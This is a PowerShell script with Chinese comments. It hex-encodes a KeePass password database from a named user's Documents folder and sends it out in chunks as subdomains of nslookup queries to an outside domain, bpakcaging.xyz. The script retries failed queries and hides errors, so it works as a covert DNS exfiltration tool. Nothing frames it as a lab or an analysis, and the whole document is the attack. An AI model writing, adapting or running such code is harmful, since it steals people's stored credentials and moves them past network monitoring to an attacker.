$file = 'C:\Users\j.westcott\Documents\protected_data.kdbx' # (更改自己的路徑)
$destination = "8.8.8.8" # 請確保你有定義目標 DNS 伺服器      
$maxRetries = 3          # 失敗時最多重試次數

#更改bpakcaging.xyz

if (Test-Path $file) {
    $bytes = [System.IO.File]::ReadAllBytes($file)
    $hex = ($bytes | ForEach-Object { $_.ToString("X2") }) -join ''
    
    # 每 50 字元切一塊，過濾空值
    $chunks = $hex -split '(.{50})' | Where-Object { $_ -ne "" }
    $total = $chunks.Count
    $current = 0

    foreach ($line in $chunks) {
        $current++
        $domain = "$($line.Trim()).bpakcaging.xyz"
        $success = $false
        $retryCount = 0

        # 重試邏輯迴圈
        while (-not $success -and $retryCount -lt $maxRetries) {
            try {
                # 執行 nslookup 並將所有輸出(成功與錯誤) 丟進 $null
                # 使用 2>$null 隱藏錯誤訊息
                nslookup -q=A $domain $destination >$null 2>$null
                
                # 檢查最後一個指令的執行狀態 ($? 為 True 代表成功)
                if ($?) {
                    $success = $true
                    Write-Host "[$current/$total] 成功傳送: $line..." -ForegroundColor Cyan
                }
                else {
                    throw "NSLookup 查詢失敗"
                }
            }
            catch {
                $retryCount++
                Write-Host "[$current/$total] 失敗！正在進行第 $retryCount 次重試..." -ForegroundColor Yellow
                Start-Sleep -Seconds 1 # 稍微停頓，避免被伺服器封鎖
            }
        }

        if (-not $success) {
            Write-Host "[$current/$total] 警告：達到最大重試次數，跳過此區塊。" -ForegroundColor Red
        }
    }
    Write-Host "所有封包處理完成！" -ForegroundColor Green
}
else {
    Write-Host "錯誤：找不到檔案 $file" -ForegroundColor Red
}